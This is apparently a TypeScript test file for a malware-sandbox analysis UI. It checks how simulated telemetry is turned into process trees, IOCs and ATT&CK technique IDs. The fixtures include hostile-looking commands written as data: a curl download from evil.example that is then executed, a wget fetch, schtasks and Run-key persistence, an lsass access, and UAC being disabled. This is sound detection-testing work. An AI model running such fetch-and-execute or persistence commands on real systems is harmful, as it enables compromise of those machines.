import { describe, expect, it } from 'vitest'
import {
  applyEvents,
  dnsAskers,
  emptyWorkspace,
  fileTechniques,
  guestNetIndex,
  important,
  indicatorsOf,
  iocsOf,
  processOfConn,
  processTree,
  registryTechniques,
  sha256Of,
  sliceStream,
  statusPill,
  techniquesOf,
  timeshift,
} from './liveWorkspace'

const hello = {
  k: 'hello',
  run: 'run_ab',
  route: 'linux-sandbox',
  job: 'j',
  published_at: 1000,
  ends_by: 1300,
  interactive: true,
  control_mode: 'hybrid',
  guest_net: '192.0.2.10',
  sources: { network: { live: true }, processes: { live: true } },
}

describe('the live workspace model', () => {
  it('folds connections, DNS, HTTP and its response, processes and files', () => {
    const s = applyEvents(emptyWorkspace(), [
      hello,
      {
        k: 'conn',
        conn: 'tcp-1',
        proto: 'tcp',
        client: '192.0.2.10:4000',
        server: '203.0.113.5:80',
        server_ip: '203.0.113.5',
        server_port: 80,
        first: 1001,
      },
      {
        k: 'dns',
        t: 1001,
        qname: 'evil.example',
        qtype: 'A',
        response: false,
        answers: [],
      },
      {
        k: 'http',
        id: 'tcp-1#1',
        conn: 'tcp-1',
        t: 1002,
        method: 'POST',
        url: 'http://evil.example/x',
        host: 'evil.example',
        req_headers: [['Host', 'evil.example']],
        req_body_offset: 60,
        req_body_len: 5,
      },
      {
        k: 'http_response',
        id: 'tcp-1#1',
        status: 200,
        resp_headers: [['Content-Type', 'application/octet-stream']],
        content_type: 'application/octet-stream',
      },
      {
        k: 'proc',
        pid: 10,
        ppid: 1,
        name: 'sh',
        cmd: 'sh -c curl http://evil.example/x -o /tmp/x',
        t: 1003,
      },
      {
        k: 'proc',
        pid: 11,
        ppid: 10,
        name: 'x',
        cmd: '/tmp/x',
        exe: '/tmp/x',
        t: 1004,
      },
      { k: 'proc_exit', pid: 11, t: 1005 },
      {
        k: 'file',
        op: 'write',
        path: '/tmp/x',
        size: 10,
        sha256: 'a'.repeat(64),
        magic: 'elf',
        t: 1003,
      },
      {
        k: 'control',
        control_mode: 'hybrid',
        controllable: true,
        mode: 'automation',
        started: 1000,
        ends_by: 1300,
        cap_ends_by: 1600,
      },
    ])
    expect(s.connOrder).toEqual(['tcp-1'])
    expect(s.http['tcp-1#1']?.status).toBe(200)
    expect(important.http(s.http['tcp-1#1']!, [])).toBe(true)
    expect(processTree(s).map((n) => [n.proc.pid, n.depth])).toEqual([
      [10, 0],
      [11, 1],
    ])
    expect(s.procs[11]?.exited).toBe(1005)
    expect(statusPill(s).label).toBe('Automated')
    const iocs = iocsOf(s)
    expect(iocs.map((i) => `${i.kind}:${i.value}`)).toEqual(
      expect.arrayContaining([
        'domain:evil.example',
        'ip:203.0.113.5',
        'url:http://evil.example/x',
        `sha256:${'a'.repeat(64)}`,
      ]),
    )
    expect(iocs.some((i) => i.value === '192.0.2.10')).toBe(false)
  })

  it("keeps each Suricata alert's whole EVE record (APIARY#4369)", () => {
    const raw = {
      event_type: 'alert',
      src_ip: '192.0.2.10',
      dns: { queries: [{ rrname: 'apiary-ids-selftest.example.com' }] },
      alert: { signature_id: 9436901, signature: 'self-test', severity: 3 },
    }
    const s = applyEvents(emptyWorkspace(), [
      hello,
      {
        k: 'alert',
        t: '2026-12-06T04:20:10.500000+0000',
        src: '192.0.2.10:40000',
        dst: '192.0.2.1:53',
        proto: 'UDP',
        sid: 9436901,
        signature: 'self-test',
        severity: 3,
        level: 'low',
        app_proto: 'dns',
        raw,
      },
      {
        k: 'alert',
        t: '2026-12-06T04:20:11+0000',
        src: '192.0.2.10:1',
        dst: '192.0.2.1:80',
        signature: 'old bridge',
        severity: 1,
        level: 'high',
      },
    ])
    expect(s.alerts[0]).toMatchObject({ sid: 9436901, app_proto: 'dns', raw })
    expect(s.alerts[1].raw).toBeNull()
  })

  it('starts again on a new hello (a reopened feed replays the run)', () => {
    const once = applyEvents(emptyWorkspace(), [
      hello,
      { k: 'dns', qname: 'a.example', t: 1 },
    ])
    const again = applyEvents(once, [hello])
    expect(again.dns).toEqual([])
  })

  it('says who drives', () => {
    const s = applyEvents(emptyWorkspace(), [
      hello,
      {
        k: 'control',
        controllable: true,
        mode: 'analyst',
        started: 1000,
        ends_by: 2000,
      },
    ])
    expect(statusPill(s).label).toBe('Interactive: you control this VM')
    expect(
      statusPill(applyEvents(s, [{ k: 'end', reason: 'run ended' }])).label,
    ).toBe('Ended')
  })

  it('derives techniques only from what a process did', () => {
    expect(
      techniquesOf({ cmd: 'sh -c wget http://x/y' }).map((t) => t.id),
    ).toEqual(['T1059.004', 'T1105'])
    expect(techniquesOf({ cmd: '/usr/bin/sleep 5' })).toEqual([])
    expect(
      indicatorsOf({ cmd: 'crontab -l', exe: '/usr/bin/crontab' }),
    ).toContain('persistence')
    expect(
      indicatorsOf({
        cmd: 'python3 /usr/local/sbin/honeypot-interact --seconds 437 --out /x',
        exe: '/usr/bin/python3',
      }),
    ).toEqual([])
    expect(
      fileTechniques([
        { op: 'write', path: '/etc/cron.d/x', magic: 'text' },
      ]).map((t) => t.id),
    ).toEqual(['T1053.003'])
  })

  it('cuts a body out of the stream by offset', () => {
    const b64 = (t: string) => btoa(t)
    const msgs = [
      { dir: 'out', offset: 0, data: b64('POST / HTTP/1.1\r\n\r\nAB') },
      { dir: 'out', offset: 21, data: b64('CDE') },
      { dir: 'in', offset: 0, data: b64('zz') },
    ]
    expect(new TextDecoder().decode(sliceStream(msgs, 'out', 19, 5))).toBe(
      'ABCDE',
    )
  })

  it('shows time from the run start', () => {
    expect(timeshift(1012.34, 1000)).toBe('+12.3 s')
    expect(timeshift('1970-01-01T00:16:50Z', 1000)).toBe('+10.0 s')
  })

  // APIARY#4370: the Windows guest's live telemetry (Sysmon over its serial line).
  it('folds the Windows guest telemetry: processes, files, registry, connections, DNS, boots, health', () => {
    const exe = 'C:\\Users\\s\\AppData\\Local\\Temp\\a.exe'
    const s = applyEvents(emptyWorkspace(), [
      {
        ...hello,
        route: 'windows-sandbox',
        guest_net: '10.10.10.',
        sources: {
          processes: { live: true },
          registry: { live: true },
          guest_network: { live: true },
        },
      },
      { k: 'boot', boot: 1, since: 0, t: 1000 },
      {
        k: 'proc',
        source: 'guest',
        pid: 4242,
        ppid: 100,
        name: 'a.exe',
        exe,
        cmd: 'cmd.exe /c schtasks /create /tn x /tr a.exe',
        user: 'D\\s',
        integrity: 'Medium',
        parent_exe: 'C:\\Windows\\explorer.exe',
        hashes: `SHA256=${'AB'.repeat(32)},MD5=00`,
        boot: 1,
        tooling: false,
        data: { Company: 'x', Nested: { no: 1 } },
        t: 1001,
      },
      {
        k: 'proc',
        source: 'guest',
        pid: 777,
        ppid: 1,
        name: 'powershell.exe',
        exe: 'C:\\Windows\\powershell.exe',
        cmd: 'powershell -File C:\\Analysis\\orchestrator.ps1 wevtutil cl x',
        tooling: true,
        t: 1001,
      },
      {
        k: 'file',
        source: 'guest',
        op: 'create',
        path: 'C:\\Users\\s\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\x.lnk',
        process: exe,
        pid: 4242,
        t: 1002,
      },
      {
        k: 'reg',
        source: 'guest',
        op: 'set',
        key: 'HKU\\S-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\x',
        details: exe,
        process: exe,
        pid: 4242,
        t: 1003,
      },
      {
        k: 'reg',
        source: 'guest',
        op: 'set',
        key: 'HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\EnableLUA',
        details: 'DWORD (0x00000000)',
        process: 'C:\\Windows\\powershell.exe',
        pid: 777,
        tooling: true,
        t: 1003,
      },
      {
        k: 'gnet',
        source: 'guest',
        proto: 'tcp',
        initiated: true,
        src: '10.10.10.2',
        sport: 50000,
        dst: '203.0.113.9',
        dport: 443,
        process: exe,
        pid: 4242,
        t: 1004,
      },
      {
        k: 'gdns',
        source: 'guest',
        qname: 'C2.example',
        status: 0,
        results: '203.0.113.9;',
        process: exe,
        pid: 4242,
        t: 1004,
      },
      {
        k: 'gsys',
        source: 'guest',
        eid: 10,
        what: 'process accessed',
        process: exe,
        pid: 4242,
        target: 'C:\\Windows\\System32\\lsass.exe',
        target_pid: 600,
        access: '0x1010',
        t: 1005,
      },
      {
        k: 'telemetry',
        sent_rid: 40,
        head_rid: 42,
        own_skipped: 3,
        guest_errors: 0,
        t: 1006,
      },
      {
        k: 'telemetry_host',
        received: 44,
        written: 44,
        dropped: { rate: 0, bad_crc: 2 },
        t: 1006,
      },
      { k: 'boot', boot: 2, since: 40, t: 1100 },
    ])
    expect(s.hello?.sources.registry.live).toBe(true)
    expect(s.procs[4242]?.parentExe).toBe('C:\\Windows\\explorer.exe')
    expect(s.procs[4242]?.raw).toEqual({ Company: 'x' })
    expect(indicatorsOf(s.procs[4242]!)).toEqual(
      expect.arrayContaining(['script', 'persistence', 'tmp-exec']),
    )
    expect(indicatorsOf(s.procs[777]!)).toEqual([])
    expect(techniquesOf(s.procs[4242]!).map((t) => t.id)).toEqual([
      'T1059.003',
      'T1053.005',
    ])
    expect(techniquesOf(s.procs[777]!)).toEqual([])
    expect(registryTechniques(s.reg).map((t) => t.id)).toEqual(['T1547.001'])
    expect(fileTechniques(s.files).map((t) => t.id)).toEqual(['T1547.001'])
    expect(important.reg(s.reg[0])).toBe(true)
    expect(important.reg(s.reg[1])).toBe(false)
    expect(important.gsys(s.gsys[0])).toBe(true)
    expect(s.boots.map((b) => b.boot)).toEqual([1, 2])
    expect(s.telemetry).toMatchObject({
      sentRid: 40,
      headRid: 42,
      received: 44,
      dropped: { bad_crc: 2 },
    })
    const conn = { client: '10.10.10.2:50000', serverIp: '203.0.113.9' }
    expect(processOfConn(guestNetIndex(s.gnet), conn)?.pid).toBe(4242)
    expect(
      processOfConn(guestNetIndex(s.gnet), {
        ...conn,
        client: '10.10.10.2:50001',
      }),
    ).toBeUndefined()
    expect(dnsAskers(s.gdns).get('c2.example')).toEqual(['a.exe'])
    expect(sha256Of(s.procs[4242]!.hashes)).toBe('ab'.repeat(32))
    const iocs = iocsOf(s)
    expect(
      iocs.some((i) => i.kind === 'domain' && i.value === 'c2.example'),
    ).toBe(true)
    expect(iocs.some((i) => i.kind === 'ip' && i.value === '203.0.113.9')).toBe(
      true,
    )
    expect(
      iocs.some((i) => i.kind === 'sha256' && i.value === 'ab'.repeat(32)),
    ).toBe(true)
  })
})

describe('a reboot lengthens the session (APIARY#4431)', () => {
  it('reads reboot_allowance from the control state, 0 when absent', () => {
    const control = {
      k: 'control',
      control_mode: 'automatic',
      controllable: false,
      mode: 'automation',
      started: 1000,
      ends_by: 1420,
      cap_ends_by: 1420,
    }
    const s = applyEvents(emptyWorkspace(), [
      { ...control, reboot_allowance: 120 },
    ])
    expect(s.control?.rebootAllowance).toBe(120)
    expect(s.control?.endsBy).toBe(1420)
    const w = applyEvents(emptyWorkspace(), [control])
    expect(w.control?.rebootAllowance).toBe(0)
  })
})

describe('a CAPE session has a fixed end (APIARY#4370)', () => {
  it('reads fixed_end from the control state', () => {
    const s = applyEvents(emptyWorkspace(), [
      {
        k: 'control',
        control_mode: 'hybrid',
        controllable: true,
        mode: 'automation',
        started: 1000,
        ends_by: 1300,
        cap_ends_by: 1300,
        fixed_end: true,
      },
    ])
    expect(s.control?.fixedEnd).toBe(true)
    const w = applyEvents(emptyWorkspace(), [
      {
        k: 'control',
        control_mode: 'hybrid',
        controllable: true,
        mode: 'automation',
        started: 1000,
        ends_by: 1300,
        cap_ends_by: 1600,
      },
    ])
    expect(w.control?.fixedEnd).toBe(false)
  })
  it('CAPE monitor rows keep their source and raw API call', () => {
    const s = applyEvents(emptyWorkspace(), [
      {
        k: 'reg',
        source: 'cape',
        origin: 'sample',
        t: 1001,
        op: 'set',
        key: 'HKCU\\Software\\Run\\x',
        details: 'C:\\run.bat',
        process: 'C:\\a.exe',
        pid: 7,
        data: { Api: 'NtSetValueKey', Type: '1' },
      },
    ])
    expect(s.reg[0]).toMatchObject({
      source: 'cape',
      origin: 'sample',
      raw: { Api: 'NtSetValueKey', Type: '1' },
    })
  })
})

describe('counts per process instance (APIARY#4399)', () => {
  it('keeps the host’s latest count per instance and kind', () => {
    const s = applyEvents(emptyWorkspace(), [
      { k: 'hello', per_process_note: 'Not recorded per process: modules.' },
      { k: 'proc', pid: 4, inst: 'a' },
      { k: 'reg', pid: 4, inst: 'a', inst_n: 1 },
      { k: 'reg', pid: 4, inst: 'a', inst_n: 2 },
      { k: 'gdns', pid: 4, inst: 'a', inst_n: 1 },
      { k: 'file', inst: '', inst_n: 3 },
    ])
    expect(s.procs[4]?.inst).toBe('a')
    expect(s.perProcess.get('a')).toEqual({ registry: 2, network: 1 })
    expect(s.perProcess.get('')).toEqual({ files: 3 })
    expect(s.hello?.perProcessNote).toBe('Not recorded per process: modules.')
    // A reopened feed replays from its start.
    expect(applyEvents(s, [{ k: 'hello' }]).perProcess.size).toBe(0)
  })
})
